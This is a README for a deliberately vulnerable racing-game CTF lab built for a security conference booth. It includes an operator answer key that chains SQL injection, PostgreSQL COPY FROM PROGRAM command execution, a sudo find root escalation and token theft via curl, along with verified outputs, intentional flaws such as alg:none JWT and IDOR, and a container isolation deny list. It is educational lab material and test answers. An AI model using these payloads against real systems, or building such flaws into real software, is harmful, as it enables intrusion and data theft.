# N1TRO GRAND PRIX · 해킹 레이스

OWASP Korea Day 2026 TEAM N1TRO 부스 게임입니다. 겉으로는 평범한 3D F1 레이싱 게임(WebGL, 봇 9대와 3랩 결승)이고,
그 안에 레드팀 체인 4단계가 숨어 있습니다. 참가자는 라이브 타이밍 검색창 하나로 SQL 인젝션에서
시작해 DB 서버 셸, root, 사내 설계도 탈취까지 갑니다. 게임 기능 안에 보너스 과제 5개도 따로 있습니다.

> **부스 당일에 볼 것은 이 문서가 아니라 [BOOTH.md](BOOTH.md) 입니다.** 켜는 순서, 판 사이에
> 할 일, 장애 대응, Docker 가 안 켜질 때까지 한 장에 있습니다. 여기 README 는 개발용이라
> 정답이 섞여 있어 참가자 뒤에서 열 수 없습니다.

> **이 리포에는 정답이 전부 들어 있습니다.** 아래 정답 해설, `lab/init.sql` 의 숨은 운영 메모,
> `lab/verify.py` 의 합격 테스트에 체인 4단계 입력이 그대로 적혀 있습니다. 부스를 돌리기 전에
> 참가자에게 이 주소를 알려 주지 마세요.

## 협업

TEAM N1TRO 안에서 같이 만드는 리포입니다. 외부 패키지가 없으니 클론하고 바로 돌아갑니다.

```bash
git clone https://github.com/s2ongmo/n1tro-grand-prix.git
cd n1tro-grand-prix
python server.py        # http://localhost:8079
python tests.py         # 서버와 게임 규칙 테스트. 커밋 전에 한 번
node --test tests_race3d.cjs tests_frontend.cjs  # 주행 물리와 화면 회귀 테스트
```

도커는 랩(`lab/`)을 손볼 때만 필요합니다. 차량 물리, 렌더러, 화면 흐름, 타이밍 타워는 도커 없이
그대로 개발됩니다. 랩이 꺼져 있으면 체인 테스트 3개만 건너뛰고 나머지는 통과합니다.

| 고치려는 것 | 볼 파일 |
|---|---|
| 차량 물리, 봇 9대, 랩·섹터·DRS·ERS | `public/race3d.js` |
| 3D 렌더링, 카메라, 효과 | `public/gl3d.js` |
| 서킷 모양 (중심선, 구간, 배치물) | `public/track3d.js` |
| 화면 흐름, Esc 메뉴, 브리핑 | `public/game3d.js` |
| 서버 API, 세션, 타이밍 타워 | `server.py` |
| 취약점과 점수 | `game.py` (`# 취약점 Vn` 주석) |
| 체인 4단계 판정, 힌트 시계 | `lab_link.py` |
| 랩 컨테이너 셋 | `lab/` |

규칙 세 가지.

1. `lab/.env` 와 `data/` 는 커밋하지 않습니다 (`.gitignore` 에 있습니다). 앞쪽에는 그 판의 설계
   서버 토큰과 DB 비밀번호가, 뒤쪽에는 참가자 이름이 들어갑니다. 형식은 `lab/.env.example` 입니다.
2. `main` 에 직접 밀지 말고 브랜치를 따서 PR 로 올립니다. 올리기 전에 `python tests.py` 를,
   랩을 고쳤으면 `cd lab && py -I verify.py` 까지 통과시킵니다.
3. 격리 설정은 `lab/compose.yaml` 주석의 금지 목록을 지킵니다. `privileged`,
   `/var/run/docker.sock` 마운트, 노트북 폴더 마운트, `network_mode: host`, `pid: host` 중
   하나라도 들어가면 부스 노트북이 열립니다.

### 운영 PC 자동 배포

부스 운영 PC는 Windows 예약 작업으로 `auto-deploy-windows.ps1` 을 1분마다 실행합니다. `origin/main` 에
새 fast-forward 커밋이 생기면 별도 후보 폴더에서 테스트한 뒤, 진행 중인 레이스가 없을 때만 pull 하고
서버를 재시작합니다. `lab/` 변경이 포함된 경우에만 Docker 랩도 다시 빌드하고 검증합니다. 로컬에 추적
중인 변경이 있거나 테스트가 실패하면 현재 서버를 그대로 유지하며, 로그는
`%LOCALAPPDATA%\N1TROGrandPrix\auto-deploy.log` 에 남습니다. 운영 PC의 예약 작업 이름은
`N1TRO Grand Prix Auto Deploy` 입니다. 예약 시간을 기다리지 않고 확인하려면 Windows 작업 스케줄러에서
이 작업을 실행하면 됩니다.

외부 공개용 Cloudflare Tunnel 은 `start-cloudflare-tunnel-windows.ps1` 과 예약 작업
`N1TRO Grand Prix Tunnel` 이 1분마다 상태를 확인하고, Windows 로그인 뒤 꺼져 있으면 다시 켭니다.
터널 토큰은 명령줄이나 저장소에 두지 않고 현재 Windows 사용자만 복호화할 수 있는 DPAPI 파일로 보관합니다.

## 실행

Python 3.11 이상만 있으면 됩니다 (외부 패키지, 외부 이미지, 인터넷 연결 모두 필요 없음).

```
python server.py            # http://localhost:8079
python server.py --reset    # 타이밍 타워 기록 지우기 (행사 전에 한 번)
python tests.py             # 서버 테스트
```

Windows 는 `start-windows.bat`, macOS 는 `start-mac.command` 를 더블클릭해도 됩니다.

| 주소 | 용도 |
|---|---|
| `http://localhost:8079/` | 게임. 참가자가 보는 화면은 이것 하나입니다 |
| `http://localhost:8079/booth` | 부스 노트북용. 게임을 테두리 없이 꽉 채웁니다 |
| `http://localhost:8079/tower` | 부스 모니터용 순위표 (3초마다 갱신) |

크롬이나 엣지에서 F11 전체 화면을 권장합니다 (WebGL2 필요, 외부 라이브러리 없음). 게임 창이 가려지거나 뒤로 가면
브라우저가 화면 갱신을 늦추니 게임 창을 앞에 두세요. 다른 창을 누르면 게임은 일시정지되고, 게임 화면을 누르면
다시 달립니다.

해킹용 별도 화면은 없고, **게임 화면은 숨은 과제를 말하지 않습니다** (2026-11-15). 의뢰서, 4단계
진행판, 설계도 제출 경로는 응답 패킷(`briefing`, `chain`)에만 실립니다. 화면에 새로 생기는 것은 둘뿐입니다.
2단계를 통과하면 <kbd>Esc</kbd> 메뉴에 타이밍 서버 콘솔, 3단계를 통과하면 설계도 제출. 취약점은 전부
서버 쪽에 있고, 입구는 게임의 라이브 타이밍 검색창입니다.

## 한 판 흐름 (최대 10분)

1. 이름 입력, 브리핑 확인 (이때는 시계가 안 돕니다)
2. 그리드로 를 누르면 빨간불 5개가 꺼지면서 출발, 10분 제한 시간 시작 (해킹 예산 7분 30초)
3. 3랩 결승을 달립니다. 숨은 과제를 찾은 사람은 라이브 타이밍 검색창으로 서버를 공격하고,
   꺼낸 설계도를 <kbd>Esc</kbd> 메뉴의 설계도 제출에 넣습니다
4. 체커기 또는 시간 종료 시 결과 화면, 타이밍 타워 두 부문에 기록

### 타이어와 의무 피트

3랩 결승의 출발 타이어로 의무 피트 횟수가 정해집니다. 소프트 출발은 타이어 교체를 포함한
피트 스톱 **2회**, 미디엄과 하드 출발은 **1회**를 완료해야 정상 완주입니다. 출발 뒤에는
이 기준이 바뀌지 않습니다. 같은 컴파운드라도 새 세트로 교체하면 인정되며, 교체 없이
피트를 통과하는 것은 횟수에 포함되지 않습니다.

| 타이어 | 새 타이어의 성격 | 마모와 운영 |
|---|---|---|
| 소프트 | 가장 높은 접지력과 빠른 페이스 | 가장 빨리 닳으므로 짧은 스틴트에 적합. 의무 피트 2회 |
| 미디엄 | 속도와 수명의 균형 | 중간 마모. 의무 피트 1회 |
| 하드 | 새 타이어의 속도는 낮지만 안정적인 성능 유지 | 가장 느린 마모. 의무 피트 1회 |

새 타이어의 고유 성능 비교는 마모를 고정한 **동일 직선 거리 4,635.664m**를 기준으로
소프트 55.0초, 미디엄 60.0초, 하드 약 65.6초입니다. 실제 주행에서는 마모가 켜집니다.
한 서킷 길이의 직선에서는 소프트가 가장 빠르지만, 거의 두 바퀴 거리를 무교체로 달리면
마모된 소프트가 미디엄보다 느려집니다. 실제 랩타임은 코너, 마모, 윙, DRS와 ERS 사용에 따라 달라집니다.
물리 수치를 바꾸면 `node tests_race3d.cjs`의 비교 측정과 정상 랩 하한을 함께 확인합니다.

피트 요청은 `P`입니다. 의무 횟수를 채울 마지막 기회에는 게임이 자동으로 피트에 진입합니다.
피트 박스에서 새 타이어를 고른 뒤 정비가 끝나야 횟수가 올라갑니다. 봇에게도 의무 피트 시간이
반영되며, 정상 완주와 완주 랭킹은 서버의 정비 완료 기록으로 판정합니다.

Esc 메뉴나 창 전환은 차량을 멈추지만 서버의 10분 제한 시간은 계속 흐릅니다. 메뉴의 남은
시간을 확인하세요. 새로고침으로 돌아왔을 때는 이미 저장된 랩과 피트 횟수를 유지하며,
출발 후 주행 경로를 복구할 수 없는 현재 랩은 완주 랭킹에서 제외됩니다. 출발 신호 중의
새로고침은 남은 신호 시간을 그대로 이어갑니다.

조작: ↑ 가속, ↓ 브레이크, ← → 조향, Space DRS 열기/닫기, Shift 드리프트, Ctrl 또는 N 을 누르고 있으면
ERS 부스트, C 카메라(추격/온보드), P 피트 인, R 트랙 복귀, Esc 메뉴, M 소리. WASD 는 받지 않습니다.
게임패드는 왼쪽 스틱 조향, RT 가속, LT 브레이크, A 부스트, X 드리프트, Y DRS 입니다.

게임 기능: 3D 서킷 2.57 km (헤어핀, 시케인, S자, 고저차), 차가 실제로 방향을 틀고 미끄러지는 물리 (속도가 높을수록
다운포스로 그립이 커지고, 잔디에서는 그립이 절반), 출발 신호, DRS (DRS 구간 두 곳에서 Space), ERS 부스트 배터리
(브레이크로 충전), 슬립스트림, 타이어 마모 (소프트/미디엄/하드), 피트 스톱 (제한 속도 80 km/h, 크루 교체), 스피드 트랩,
팀 무전, 레이스 컨트롤 메시지, 라이브 타이밍 검색, 차고 세팅, 상점, 봇 9대.

참고로 실제 F1 은 2026 시즌부터 DRS 를 없애고 액티브 에어로(스트레이트 모드)와 오버테이크 모드로 바꿨습니다.
이 게임은 요청대로 DRS 로 만들었고, 열리는 조건은 2026 스트레이트 모드처럼 "구간 안이면 누구나"입니다.

## 순위 (두 부문: 해킹 트랙, 레이스 트랙)

| 부문 | 기준 | 비고 |
|---|---|---|
| 플래그 제출 랭킹 | 빨간불이 꺼진 순간부터 그 판의 설계도(flag)를 꺼낸 순간까지. 빠른 순 | 랩 응답에서 그 판의 설계도를 실제로 꺼냈거나, 같은 판의 1~3단계를 통과한 뒤 `POST /api/v1/chain/flag` 로 제출해야 합니다. flag 끝의 4자 꼬리는 판마다 바뀝니다 |
| 완주 랭킹 | 3랩을 다 돈 총 시간 (랩타임 합). 빠른 순 | 필수 교체 피트를 완료하고 세 랩이 모두 정직해야 합니다. 랩타임 변조(V1)·엔진 출력 변조(V3)·크레딧 복사(V4)를 한 판, 화면이 메모리 조작을 감지한 랩, 재측정 하한인 41.000초보다 빠르거나 실제로 흐른 시간보다 빠른 랩이 하나라도 있으면 제외 |

부문마다 드라이버 이름별 최고 기록 하나만 올라갑니다. 결과 화면에는 레이스 순위와 레이스 포인트(F1 포인트),
완주 랭킹만 나옵니다. 플래그 제출 랭킹과 체인 해설, 체인·보너스 점수, 총점은 게임 화면에 나오지 않고
타이밍 타워와 응답 패킷에만 남습니다. 숨은 과제를 화면이 말하면 숨긴 의미가 없기 때문입니다.
같은 내용은 `/api/session/state` 응답(`chain_debrief`, `points` 등)에 그대로 있습니다. 2026-11-15 에 서킷 레코드·해킹 점수·스피드 트랩 세 부문을 이 두
부문으로 바꿨습니다.

## 참가자가 쓰는 것

게임이 해킹 도구를 쥐여 주지 않습니다. 실제 레드팀처럼, 눈에 보이는 입구 하나와 참가자 자기 도구로 시작합니다.

| 쓰는 것 | 어디 |
|---|---|
| 라이브 타이밍 검색창 | <kbd>Esc</kbd> 메뉴 → 라이브 타이밍. 체인 1단계(SQL 인젝션)의 유일한 입구입니다 |
| 의뢰서와 4단계 진행판 | 화면에는 없습니다. `POST /api/session/start` 응답의 `briefing`, 그리고 `/api/session/state`·`/api/v1/chain/board`·검색 응답의 `chain` 에만 실립니다 |
| 타이밍 서버 콘솔 | <kbd>Esc</kbd> 메뉴 → 2단계를 한 번 성공하면 생깁니다. 명령만 치면 2단계 구문으로 감싸 보냅니다 |
| 설계도 제출 | <kbd>Esc</kbd> 메뉴 → 3단계(root)를 통과하면 생깁니다. `POST /api/v1/chain/flag` 에 `{"flag": "..."}` 를 직접 보내도 됩니다 |
| 브라우저 개발자 도구 / Burp | 보너스 과제 5개는 API 요청을 직접 만들어 보내야 합니다 |

| 단계 | 하는 일 |
|---|---|
| 1 | 검색창에 `'` 하나를 넣어 DB 오류를 띄우고, 숨겨 둔 운영 메모를 꺼냅니다 |
| 2 | 그 메모가 알려 준 사실(앱이 DB 슈퍼유저로 붙어 있음)로 `COPY ... FROM PROGRAM` 명령 실행을 얻습니다 |
| 3 | 콘솔에서 `sudo -l` 을 보고 `find -exec` 로 root 가 됩니다 |
| 4 | root 로만 읽히는 파일에서 사내 설계 서버 토큰을 꺼내 설계도를 가져옵니다 |

## 정답 해설 (운영진용, 참가자에게 보여 주지 마세요)

| # | 게임 기능 | 취약점 | 영향도 | 공격 방법 | 분류 |
|---|---|---|---|---|---|
| V1 | 랩 기록 | 서버가 클라이언트가 잰 랩타임을 믿음 | 중간 100 | `POST /api/v1/laps` 를 직접 보내 `lap_ms` 를 1000 으로. 재측정한 위조 판정선인 40초보다 빠른 랩이 기록되면 인정 | A06:2025 · CWE-602 |
| V2 | 팀 무전 | 팀 번호 검사 없음 (IDOR) | 중간 100 | `GET /api/v1/teams/7/radio` 의 7 을 1 로. 다른 팀 무전에 V3, V4, V5, V6 단서가 있음 | A01:2025 · CWE-639 |
| V3 | 차고 | 받은 JSON 을 통째로 반영 (Mass Assignment) | 높음 200 | `PATCH /api/v1/garage/car` 에 `"power_kw": 960`, `"drs": "always"`, `"engine_map": "overtake"` 등 | A08:2025 · CWE-915 |
| V4 | 상점 | 음수 수량 검사 없음 | 높음 200 | `POST /api/v1/shop/order` 에 `"qty": -100`. 크레딧이 늘어 N1TRO 오버부스트(5000, ERS 부스트 강화)를 살 수 있음 | A06:2025 · 비즈니스 로직 |
| V5 | 라이브 타이밍 검색 | 검색어를 SQL 에 이어 붙임 | 치명 300 | 검색창에 `' OR 1=1 --`. 숨은 줄과 `race_control_notes` 테이블에 V6 단서 | A05:2025 · CWE-89 |
| V6 | 레이스 컨트롤 | `alg: none` JWT 를 받아 줌 | 치명 300 | 토큰 헤더 alg 를 none, role 을 race_control 로 바꾸고 서명을 비움. 저장소에 넣으면 게임 메뉴에 숨은 "레이스 디렉터"가 열려 챔피언을 실격시킬 수 있음 | A04:2025 · CWE-347 |

OWASP 분류는 top10.owasp.org/2025 의 분류별 CWE 목록과 대조해 붙였습니다 (2026-11-11 확인).

## 안전장치

- 취약점은 전부 세션마다 따로 만든 모래상자 안에서만 동작합니다. 세션은 HttpOnly 쿠키로 구분하고,
  JWT 를 위조해도 다른 참가자 세션에는 닿지 않습니다.
- SQL 인젝션이 실제로 도는 곳은 `lab/` 의 PostgreSQL 이고, 그 컨테이너는 밖으로 나가는 길이 없는
  내부망에만 있습니다. 판마다 통째로 다시 만들어 앞사람 흔적이 남지 않습니다.
- 단계 판정은 참가자가 만들 수 없는 값에 묶여 있습니다. 검색어에 그대로 들어 있던 문자열과
  DB 오류 메시지는 증거로 세지 않습니다. 그게 없으면 `' UNION SELECT NULL,'uid=0(root)',NULL,NULL --`
  한 줄로 3단계까지 올라갑니다 (2026-11-15 실측).
- 타이밍 타워, 세션 API, 정적 파일은 일부러 취약하게 만들지 않았습니다 (경로 이동 차단, JSON 만 받음,
  본문 크기 제한, CSP). 초당 요청 제한은 `/api/v1/*` 에만 걸려 있습니다. 세션 API 는 대신
  미출발 세션 밀어내기로 막습니다.
- 기본은 이 노트북에서만 접속됩니다 (`HOST=127.0.0.1`). 모니터를 다른 기기로 띄우려면 `HOST=0.0.0.0` 으로
  실행하세요. 그러면 같은 네트워크에서 게임 API 에 접속할 수 있으니 부스 전용 네트워크에서만 쓰세요.

## 설정 (환경변수)

| 이름 | 기본값 | 뜻 |
|---|---|---|
| `PORT` | 8079 | 포트 |
| `HOST` | 127.0.0.1 | 접속 허용 주소 |
| `RACE_CAP_SECONDS` | 600 | 한 판 제한 시간 (초) |
| `LAB_RESET` | 1 | 0 이면 랩 컨테이너를 다시 만들지 않고 떠 있는 랩을 그대로 씁니다 (테스트용) |
| `LAB_SEARCH_URL` | `http://127.0.0.1:8099/api/v1/timing/search` | 랩 검색 API 주소 |
| `TOWER_PATH` | `data/tower.json` | 타이밍 타워 기록 파일 |

## 파일

| 파일 | 내용 |
|---|---|
| [BOOTH.md](BOOTH.md) | **부스 당일 운영 안내.** 켜는 순서, 판 사이, 장애 대응 |
| `server.py` | HTTP 서버, 세션, 타이밍 타워 |
| `game.py` | 세션 한 판의 상태와 취약한 게임 API (`# 취약점 Vn` 주석) |
| `public/track3d.js` | 3D 서킷 (중심선, 구간, 배치물) |
| `public/race3d.js` | 게임 상태 저장소, 차량 물리, 봇 9대, 랩/섹터/DRS/ERS/피트 |
| `public/gl3d.js` | WebGL2 렌더러 (트랙, 구조물, 차, 카메라, 효과) |
| `public/net.js` | 게임 네트워크 계층 (모든 API 요청이 지나는 곳) |
| `public/game3d.js` | 게임 화면 전체. <kbd>Esc</kbd> 메뉴의 라이브 타이밍, 타이밍 서버 콘솔, 설계도 제출 포함 |
| `lab_link.py` | 게임과 도커 랩 사이의 다리. 4단계 판정, 힌트 시계, 2단계 구문 조립 |
| `public/tower.js` | 타이밍 타워 |

## 레드팀 체인 설계 기록 (구현 완료, 2026-11-12)

2026-11-12 확정. 겉모습은 지금 게임 그대로 두고, 취약점을 서버 쪽 한 줄기로 모읍니다. 목표는 사내 설계 서버에 있는
2027 차량 설계도(flag) 하나입니다. 단계마다 다음 단계의 열쇠가 나오므로, 앞 단계를 건너뛰면 뒤가 열리지 않습니다.
"무엇을 해킹해야 할지 모르겠다"는 문제를 장르 변경 없이 푸는 것이 목적입니다.

### 한 판 10분

`RACE_CAP_SECONDS` 를 420 에서 600 으로 올립니다. 참가자는 같은 10분 안에서 달리기도 하고 해킹도 합니다.
해킹 예산을 합계 450초(7분 30초)로 잡고, 남는 150초가 브리핑 읽기와 주행 시간입니다.

### 4단계 체인

| 단계 | 전술 | 취약점 | 참가자 입력 | 다음 단계로 가는 열쇠 | 예산 | 점수 |
|---|---|---|---|---|---|---|
| 1 | 정찰·초기 침투 | SQL 인젝션 (CWE-89) | 검색창에 `'` 그리고 `' OR 1=1 --` | 숨은 운영 메모: 앱이 DB 슈퍼유저로 붙고 `COPY FROM PROGRAM` 출력은 `maint_out` 에서 읽는다는 S2 단서 | 90초 | 200 |
| 2 | 실행 | DB 슈퍼유저의 프로그램 실행 권한 (CWE-250) | 같은 검색창에 `COPY ... FROM PROGRAM` 구문 | DB 서버 셸 (postgres 사용자) | 180초 | 300 |
| 3 | 권한 상승 | sudo 설정 실수 (CWE-269) | 셸에서 `sudo -l` 확인 후 find 의 `-exec` 사용 | root | 90초 | 300 |
| 4 | 내부 확산·탈취 | 평문 토큰 + 내부 서비스 무조건 신뢰 (CWE-312) | root 전용 파일의 토큰으로 내부 서버에 요청 | 설계도 flag | 90초 | 200 |

합계 1000점. 단계 이름은 MITRE ATT&CK 전술에서 가져왔습니다. 게임 화면에는 나오지 않고 응답 패킷에만 실립니다.
위 CWE 는 분류만 적어 둔 것이고, OWASP 2025 카테고리 대응은 기존 V1 ~ V6 표처럼 top10.owasp.org/2025 와 대조해 붙여야 합니다.

### 정답 (운영진용, 참가자에게 보여 주지 마세요)

| 단계 | 입력 |
|---|---|
| 1 | `'` 로 PostgreSQL 에러를 확인하고 `' OR 1=1 --` 로 숨은 줄을 봄. 확인용 `' UNION SELECT NULL, current_user, current_setting('is_superuser'), NULL --` |
| 2 | `'; COPY maint_out FROM PROGRAM 'id'; SELECT * FROM maint_out; --` |
| 3 | `sudo -l` 에서 `NOPASSWD: /usr/bin/find` 를 보고 `sudo find . -exec id \; -quit` |
| 4 | `sudo find /root -type f` 로 토큰 파일을 찾고, `sudo find <그 파일> -exec cat {} \;` 로 토큰을 꺼내 `curl -s -H "Authorization: Bearer <토큰>" <설계 서버 주소>` |

2단계를 한 번 성공하면 <kbd>Esc</kbd> 메뉴에 타이밍 서버 콘솔 이 생깁니다. 그다음부터는 명령만 치면 서버가 2단계 구문으로 감싸 보냅니다.
PostgreSQL 은 UNION 타입 검사가 엄격해서 타입을 모르는 칸은 NULL 로 채워야 합니다. MySQL 과 다른 점이라 힌트에 넣습니다.

### 힌트 (자동 공개 꺼 둠, 2026-11-15)

게임 화면이 힌트를 띄우지 않기로 하면서 자동 공개도 껐습니다. 대신 S1 숨은 운영 메모가 S2의
`COPY FROM PROGRAM`·`maint_out`·`SELECT` 핵심어를 비감점 단서로 직접 줍니다. 시계만 돌면 참가자가 보지도 못한 힌트로
20점씩 깎이기 때문입니다. 문구(`lab_link.HINTS`)와 아래 시각 표는 다시 켤 때를 위해 남겨 둡니다. 지금은
어느 응답에도 실리지 않습니다. 패킷에 실리는 단서는 단계 제목·목표(`briefing.stages`), 의뢰서
(`briefing.brief`), DB 오류 원문, 제출 경로(`chain.flag_submit`) 입니다.

켤 경우: 단계 시계는 앞 단계를 풀었을 때 0 에서 다시 시작하고, 힌트 하나당 20점(`HINT_COST`)을 뺍니다.

| 단계 | 힌트 1 | 힌트 2 |
|---|---|---|
| 1 | 30초 | 60초 |
| 2 | 45초 | 105초 |
| 3 | 30초 | 60초 |
| 4 | 30초 | 60초 |

힌트 8개가 모두 열려도 1000 - 160 = 840점이 남습니다.

### 10분에 맞추려고 줄인 것

| 줄인 것 | 이유 |
|---|---|
| 컬럼 개수 맞히기(`ORDER BY 5`) 제거 | 검색 쿼리가 네 칸 고정임을 브리핑에 적어 둡니다. 여기서 실패가 반복되면 2분이 날아갑니다 |
| 2단계 구문 조립을 서버가 함 | 참가자가 채울 곳은 명령 한 칸입니다. 배울 것은 구문 암기가 아니라 "SQL 인젝션이 서버 장악까지 간다"는 점입니다 |
| 콘솔 자동 개방 | 2단계를 한 번 성공하면 긴 구문을 다시 쓰지 않습니다 |
| 3단계 `sudo -l` 을 콘솔 빠른 버튼에 노출 | 첫 명령을 무엇으로 시작할지 몰라 멈추는 시간을 없앱니다 |

### 컨테이너 구성 (로컬 도커)

| 위치 | 역할 |
|---|---|
| 노트북 (컨테이너 밖) | 게임 서버. 화면, 세션, 점수, 타이밍 타워. 셸을 따도 순위에는 닿지 않습니다 |
| `timing` | 검색 API. 게임 서버가 검색을 이쪽으로 넘깁니다. 127.0.0.1 에만 열립니다 |
| `db` | PostgreSQL. 셸이 떨어지는 곳입니다 (postgres 에서 root 로) |
| `design` | 사내 설계 서버. flag 가 있고 `db` 에서만 닿습니다 |

`db` 와 `design` 은 밖으로 나가는 길이 없는 내부 네트워크에만 둡니다.

### 안전장치

| 넣지 않는 설정 | 이유 |
|---|---|
| `privileged`, `cap_add` | 컨테이너 root 가 노트북으로 나오는 길입니다 |
| `/var/run/docker.sock` 마운트 | 도커에 명령할 수 있으면 노트북 전체를 가집니다 |
| 노트북 폴더 마운트 | 파일이 그대로 노출됩니다 |
| `network_mode: host`, `pid: host` | 노트북의 포트와 프로세스가 보입니다 |

프로세스 수, 메모리, CPU 를 제한해 포크밤에 대비합니다. 3단계에서 sudo 가 동작해야 하므로 `no-new-privileges` 는
켜지 않습니다. 위 설정이 없으면 root 는 컨테이너 안에 머뭅니다.

판마다 초기화: 준비 완료를 누를 때 flag 꼬리와 설계 서버 토큰, DB 비밀번호를 그 판 전용 난수로 새로 씁니다.
앞사람이 남긴 흔적도, 앞사람이 알려 준 flag 나 토큰도 통하지 않습니다. flag 본문은 읽기 쉬운 문구로 유지하고
닫는 중괄호 앞에 4자 난수 꼬리를 붙입니다.
부스는 한 번에 한 명을 전제로 합니다.

### WSL 배포판으로 대체하는 안은 기각 (2026-11-12 측정)

이 노트북의 도커가 고장 난 상태라 "컨테이너 대신 WSL 배포판에 랩을 올리자"를 검토했고, 4단계가 WSL 에서
동작하는 것은 위 라이브 검증으로 이미 확인했습니다. 그런데 격리가 부스에 쓸 수 없는 수준입니다.

Alpine 배포판을 새로 만들어 `/etc/wsl.conf` 로 최대한 잠근 뒤(`automount enabled=false`,
`interop enabled=false`, `appendWindowsPath=false`) 측정한 결과입니다.

| 항목 | 결과 |
|---|---|
| `/mnt/c` 마운트 | 차단됨 (잠그기 전에는 `C:\Users\yu375` 가 그대로 보였습니다) |
| `cmd.exe` 실행 | 차단됨 |
| `WSLInterop` binfmt | **여전히 등록됨** (`enabled`, `interpreter /init`, `magic 4d5a`). 배포판 안에 PE 파일이 없어 당장은 못 쓰지만 등록 자체는 살아 있습니다 |
| `/mnt/wsl` | `docker-desktop` 과 `resolv.conf` 가 보입니다 (배포판 사이 공유 마운트) |
| `127.0.0.1:135` | **열림. 호스트 Windows RPC** |
| `127.0.0.1:445` | **열림. 호스트 SMB** |
| `192.168.1.50:135` `:445` | 닫힘 |
| 양성 대조 `127.0.0.1:9` | 닫힘 (측정 방법이 구분력 있음을 확인) |

`.wslconfig` 가 `networkingMode=mirrored` 라서 **게스트의 localhost 가 곧 호스트의 localhost** 입니다.
참가자가 설계대로 root 를 얻으면 부스 노트북의 SMB 와 RPC 에 바로 닿습니다. 막으려면 호스트 방화벽이나
미러드 해제가 필요한데 둘 다 이 랩의 권한 밖입니다. 게스트 안에서 막는 것은 의미가 없습니다. 참가자가
root 이므로 되돌릴 수 있습니다.

측정 방법 주의: 처음에 `/dev/tcp/<host>/<port>` 로 재서 전부 "닫힘" 이 나왔는데, Alpine 의 busybox ash 는
`/dev/tcp` 를 지원하지 않아 **전부 거짓 음성**이었습니다 (`can't open /dev/tcp/...: no such file`).
`nc -z` 와 양성·음성 대조를 붙여 다시 재서 위 결과를 얻었습니다.

그래서 랩은 도커로 갑니다. VirtualBox 도 대안이 됩니다 (이 호스트에서 이미 VM 6대가 돌고 있고,
NAT + 공유 폴더 없음이면 격리가 충분합니다). 다만 이미지 준비가 컨테이너보다 무겁습니다.

### 기존 V1 ~ V6 처리

| 기존 | 바뀌는 곳 |
|---|---|
| V5 SQL 인젝션 | 1단계로 옮깁니다. 세션 메모리 SQLite 에서 PostgreSQL 로 바뀝니다 |
| V1 랩타임, V2 무전, V3 엔진 출력, V4 음수 결제 | 보너스 과제로 남깁니다. 체인과 무관하게 점수만 더합니다 |
| V6 JWT alg:none | 보너스로 남깁니다. 1단계 없이도 풀려서 체인이 끊기기 때문에 체인에서는 빠집니다 |

### 코드에서 손댈 곳

| 파일 | 할 일 |
|---|---|
| `server.py` | `CAP_S` 를 600 으로. 검색 요청을 `timing` 으로 넘기는 경로 추가 |
| `game.py` | `VULNS` 와 `HINTS` 를 체인 4단계로. 힌트 자동 공개 시계, 단계 잠금, 단계별 판별 |
| 게임의 <kbd>Esc</kbd> 메뉴 | 셸 콘솔 추가, 2단계 구문 조립, 4단계 진행판 |
| 브리핑 화면 | 의뢰서 형식으로. 목표, 범위, 제한 시간, 검색 쿼리의 칸 수 |
| `compose.yaml` (새 파일) | `timing`, `db`, `design` 세 서비스와 내부 네트워크 |

### 셸 탭 프로토콜

명령 결과에 탭이나 역슬래시가 섞이거나 명령이 실패 코드로 끝나면 COPY 가 깨집니다. 그래서 셸 탭은 명령과 결과를
base64 로 감싸 주고받고 풀어서 보여 줍니다. 참가자에게는 평범한 셸로 보입니다.

### 라이브 검증 결과 (2026-11-12, PostgreSQL 17.11)

취약한 쿼리를 그대로 재현해(검색어를 `ILIKE '%...%'` 안에 문자열로 이어 붙임) 4단계를 전부 실제로 돌렸습니다.
검증 환경은 Alpine 3.24.4 WSL 배포판에 PostgreSQL 17.11, `postgres` 슈퍼유저 접속,
`/etc/sudoers.d` 에 `postgres ALL=(ALL) NOPASSWD: /usr/bin/find` 를 심은 상태입니다.

| 단계 | 입력 | 실제 출력 | 판정 |
|---|---|---|---|
| 1 | `'` | `ERROR: unterminated quoted string at or near "' ORDER BY pos"` | 통과 |
| 1 | `' OR 1=1 --` | 숨은 줄 포함 4행. `[RC NOTE] ... app DB account is still the postgres superuser` | 통과 |
| 1 | `' UNION SELECT NULL, current_user, current_setting('is_superuser'), NULL --` | `postgres` · `on` | 통과 |
| 2 | `COPY o FROM PROGRAM 'id'` | `uid=70(postgres) gid=70(postgres) groups=70(postgres)` | 통과 |
| 3 | `COPY o2 FROM PROGRAM 'sudo find . -exec id \; -quit'` | `uid=0(root) gid=0(root) groups=0(root),1(bin),2(daemon),...` · `COPY 1` | 통과 |
| 4 | `COPY o3 FROM PROGRAM 'sudo find /root -type f'` | `/root/backup/design.env` | 통과 |
| 4 | `COPY o4 FROM PROGRAM 'sudo find <그 파일> -exec cat {} \;'` | `COPY 2`. `DESIGN_URL=...` 와 토큰 두 줄 | 통과 |
| 대조군 | `Nord` (평범한 검색어) | 1행 정상 반환 | 통과 |

검증에서 확인된, 설계에 반영해야 할 사실 네 가지.

| 사실 | 반영 |
|---|---|
| `-quit` 가 실제로 출력을 1줄로 끊습니다 (`COPY 1`) | `COPY FROM PROGRAM` 의 작업 디렉터리는 PGDATA 라 파일이 많습니다. `-quit` 없이는 파일 수만큼 반복됩니다 |
| root 의 `id` 출력은 배포판마다 다릅니다 | Alpine 은 `groups=0(root),1(bin),2(daemon),...` 로 길게 나옵니다. 데비안 계열은 `groups=0(root)` 입니다. 힌트 문구에 특정 출력을 박아 넣지 않습니다 |
| 주입에 쓴 `--` 가 뒤쪽 `ORDER BY pos` 를 주석으로 지웁니다 | UNION 단계의 행 순서가 뒤섞여 보입니다. 참가자 혼동을 줄이려면 브리핑에 적어 둡니다 |
| 평문 `cat` 은 거부됩니다 | `cat: can't open '/root/backup/design.env': Permission denied`. 3단계를 거쳐야만 4단계가 열린다는 전제가 성립합니다 |

검증용 배포판과 임시 파일은 확인 직후 삭제했습니다. 운영 컨테이너는 데비안 계열 PostgreSQL 이미지를 쓸 예정이라
`id` 출력 형태만 다르고 1 ~ 4단계 동작은 같습니다.

### 아직 확인하지 못한 것

| 항목 | 상태 |
|---|---|
| 10분이 실제로 맞는지 | **미확인.** 처음 해 보는 사람 2 ~ 3명에게 시켜서 재야 합니다. 행사 전에 남은 유일한 사람 손 작업입니다 |
| 셸에서 노트북의 게임 서버에 닿지 않는지 | 확인. `lab/verify.py` 의 격리 10항목이 매번 봅니다 (양성 대조 포함) |
